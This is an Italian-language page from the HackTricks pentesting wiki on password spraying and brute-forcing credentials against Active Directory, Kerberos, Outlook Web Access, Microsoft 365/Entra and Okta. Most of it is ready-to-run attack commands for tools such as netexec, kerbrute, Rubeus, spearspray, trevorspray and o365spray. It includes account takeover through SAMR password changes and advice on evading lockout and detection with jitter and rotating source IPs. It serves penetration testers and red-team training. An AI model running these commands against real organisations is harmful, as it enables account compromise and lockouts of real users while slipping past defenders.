# Password Spraying / Brute Force

{{#include ../../banners/hacktricks-training.md}}


## **Password Spraying**

Una volta trovati diversi **nomi utente validi**, puoi provare le **password più comuni** (tenendo presente la politica delle password dell'ambiente) per ciascuno degli utenti individuati.\
Per **impostazione predefinita**, la **lunghezza** **minima** **della password** è **7**.

Anche gli elenchi di nomi utente comuni potrebbero essere utili: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Tieni presente che **potresti causare il blocco di alcuni account se provi diverse password errate** (per impostazione predefinita, più di 10).

### <span class="translation-source-anchor" id="ottenere-la-policy-delle-password"></span><span class="translation-source-anchor" id="get-password-policy"></span>Ottenere la politica delle password

Se disponi delle credenziali di un utente o di una shell come utente del dominio, puoi **ottenere la politica delle password con**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-da-linux-o-tutti"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Sfruttamento da Linux (o da tutti)

- Utilizzando **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Utilizzo di **NetExec (successore di CME)** per il password spraying mirato e a basso rumore tramite SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Usando [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(puoi indicare il numero di tentativi per evitare i blocchi):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Utilizzando [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (python) - NON CONSIGLIATO, A VOLTE NON FUNZIONA<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Con il modulo `scanner/smb/smb_login` di **Metasploit**:

![Password spraying - Forza bruta: con il modulo scanner/smb/smb login di Metasploit](<../../images/image (745).png>)

- Usando **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Da Windows

- Con la versione di [Rubeus](https://github.com/Zer1t0/Rubeus) dotata del modulo brute:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Con [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (per impostazione predefinita può ricavare gli utenti dal dominio; inoltre ottiene i criteri per le password dal dominio e limita i tentativi in base a essi):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Con [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="identificare-e-prendere-il-controllo-degli-account-con-password-must-change-at-next-logon-samr"></span><span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Identificare e prendere il controllo degli account con l'opzione "La password deve essere cambiata al prossimo accesso" (SAMR)

Una tecnica poco rumorosa consiste nel provare una password innocua o vuota su più account e individuare quelli che restituiscono STATUS_PASSWORD_MUST_CHANGE. Questo indica che la password è stata fatta scadere forzatamente e può essere cambiata senza conoscere quella precedente.<sup>[[9]](#references)[[10]](#references)</sup>

Procedura:
- Enumerare gli utenti (forzando i RID tramite SAMR) per creare l'elenco degli account da verificare:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Esegui un password spraying con una password vuota e continua sugli account per cui funziona, per individuare quelli che devono cambiare la password al prossimo accesso:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Per ogni risultato, cambia la password tramite SAMR usando il modulo di NetExec (quando è impostata l’opzione "must change", non è necessaria la vecchia password):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Note operative:
- Assicurati che l'orologio del tuo host sia sincronizzato con il DC prima di eseguire operazioni basate su Kerberos: `sudo ntpdate <dc_fqdn>`.
- Un [+] senza (Pwn3d!) in alcuni moduli (ad esempio, RDP/WinRM) indica che le credenziali sono valide, ma l'account non dispone dei diritti di accesso interattivo.

## Brute force

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-con-targeting-ldap-e-throttling-consapevole-dei-pso-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Password spraying tramite pre-autenticazione Kerberos con selezione dei bersagli via LDAP e limitazione dei tentativi in base alle PSO (SpearSpray)

Il password spraying basato sulla pre-autenticazione Kerberos genera meno rumore rispetto ai tentativi tramite SMB/NTLM o bind LDAP e si adatta meglio alle policy di blocco degli account di AD. SpearSpray combina la selezione dei bersagli tramite LDAP, un motore di pattern e la conoscenza delle policy (policy di dominio + PSO + margine rispetto a badPwdCount) per eseguire il password spraying in modo preciso e sicuro. Può anche contrassegnare in Neo4j i principal compromessi per l’analisi dei percorsi in BloodHound.<sup>[[1]](#references)</sup>

Concetti chiave:
- Individuazione degli utenti tramite LDAP con paginazione e supporto LDAPS, facoltativamente mediante filtri LDAP personalizzati.
- Filtro basato sulla policy di blocco del dominio e sulle PSO, per mantenere un margine configurabile di tentativi rispetto alla soglia ed evitare di bloccare gli utenti.
- Verifica tramite pre-autenticazione Kerberos con binding gssapi veloci (genera eventi 4768/4771 sui DC anziché 4625).
- Generazione di password basata su pattern e specifica per ciascun utente, usando variabili come i nomi e valori temporali ricavati dal pwdLastSet di ciascun utente.
- Controllo della frequenza dei tentativi tramite thread, jitter e un numero massimo di richieste al secondo.
- Integrazione facoltativa con Neo4j per contrassegnare gli utenti compromessi in BloodHound.

Utilizzo di base e individuazione:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Selezione dei target e controllo dei pattern:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Controlli per la furtività e la sicurezza:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Arricchimento di Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Panoramica del sistema di pattern (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Le variabili disponibili includono:
- {name}, {samaccountname}
- Variabili temporali ricavate dal pwdLastSet (o dal whenCreated) di ciascun utente: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Elementi per la composizione e token dell’organizzazione: {separator}, {suffix}, {extra}

Note operative:
- È preferibile interrogare l’emulatore PDC con -dc per leggere i dati più autorevoli su badPwdCount e sulle policy.
- L’azzeramento di badPwdCount viene attivato al tentativo successivo alla scadenza della finestra di osservazione; tenete conto della soglia e dei tempi per evitare problemi.
- I tentativi di pre-autenticazione Kerberos compaiono come 4768/4771 nella telemetria dei DC; usate jitter e limitazione della frequenza per confondervi con il traffico ordinario.

> Suggerimento: la dimensione predefinita delle pagine LDAP di SpearSpray è 200; modificatela con -lps secondo necessità.

## Outlook Web Access

Esistono diversi strumenti per il p**assword spraying su Outlook**.

- Con [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- con [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Con [Ruler](https://github.com/sensepost/ruler) (affidabile!)<sup>[[5]](#references)</sup>
- Con [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (Powershell)
- Con [MailSniper](https://github.com/dafthack/MailSniper) (Powershell)

Per usare uno qualsiasi di questi strumenti, servono un elenco di utenti e una password / un breve elenco di password da provare con il password spraying.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Per il password spraying nel cloud, identifica innanzitutto se il tenant è **gestito**, **federato** o **ibrido**, perché l'endpoint e il comportamento di blocco possono differire da quelli di AD on-premises. In Microsoft Entra, **Smart Lockout** modifica il modo in cui i tentativi ripetuti consumano la soglia di blocco:<sup>[[7]](#references)</sup>

- Ripetere la **stessa password errata** non continua a incrementare il contatore di blocco, ma provare **nuove password candidate** sì.
- Le posizioni **familiari** e **non familiari** hanno contatori **separati**.
- I tenant che usano **pass-through authentication (PTA)** non beneficiano del tracciamento degli hash delle password errate: trattali quindi più come obiettivi classici, sensibili ai tentativi di blocco.

In pratica, prova **una password per ogni ciclo** di password spraying, lascia un intervallo sufficiente tra i cicli e preferisci strumenti in grado di individuare l'effettivo flusso di autenticazione del tenant prima di inviare i tentativi.

- Con [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) puoi eseguire la ricognizione del tenant, individuare il `token_endpoint`, effettuare password spraying su `msol`/`adfs`/`owa`/`okta` e instradare a rotazione il traffico attraverso più indirizzi IP di uscita:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Con [**Spray365**](https://github.com/MarkoH17/Spray365), puoi preparare in anticipo un **piano di esecuzione** riprendibile, randomizzare l’ordine dei tentativi di autenticazione e applicare un **intervallo minimo tra i tentativi per ciascun utente** per rimanere al di fuori della finestra di blocco:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Con [**o365spray**](https://github.com/0xZDH/o365spray) puoi verificare il tenant, enumerare gli utenti con moduli come `onedrive` ed eseguire il password spraying tramite `oauth2` o `adfs`, mantenendo **un solo tentativo per utente** per ogni finestra di blocco. Se disponi già di un'API FireProx, specificala con `--proxy-url` per distribuire gli indirizzi IP di origine:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Le tecniche operative recenti si sono orientate anche verso il **password spraying distribuito nel cloud**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) supporta finestre temporali, la variazione dell’ordine delle password, il password spraying su ADFS/M365 e l’esfiltrazione automatica dopo l’autenticazione. In casi recenti osservati sul campo, gli attaccanti hanno usato anche l’enumerazione degli account tramite la **Microsoft Teams API** e la **rotazione delle regioni AWS** per distribuire le ondate di password spraying tra più aree geografiche di origine.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [SpearSpray – Migliora il password spraying su Active Directory con informazioni sugli utenti](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Attacchi brute-force a Kerberos con Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Uno strumento di password spraying per le credenziali di Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Password spraying su Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Password spraying su Outlook Web Access: shell remota](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Password spraying e altre attività interessanti con RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Blocco intelligente di Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: gli attaccanti scatenano TeamFiltration: campagna di acquisizione degli account](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: dal password spraying a gMSA fino a DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — LDAP anonimo → Password spraying → SeBackupPrivilege → Amministratore di dominio](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
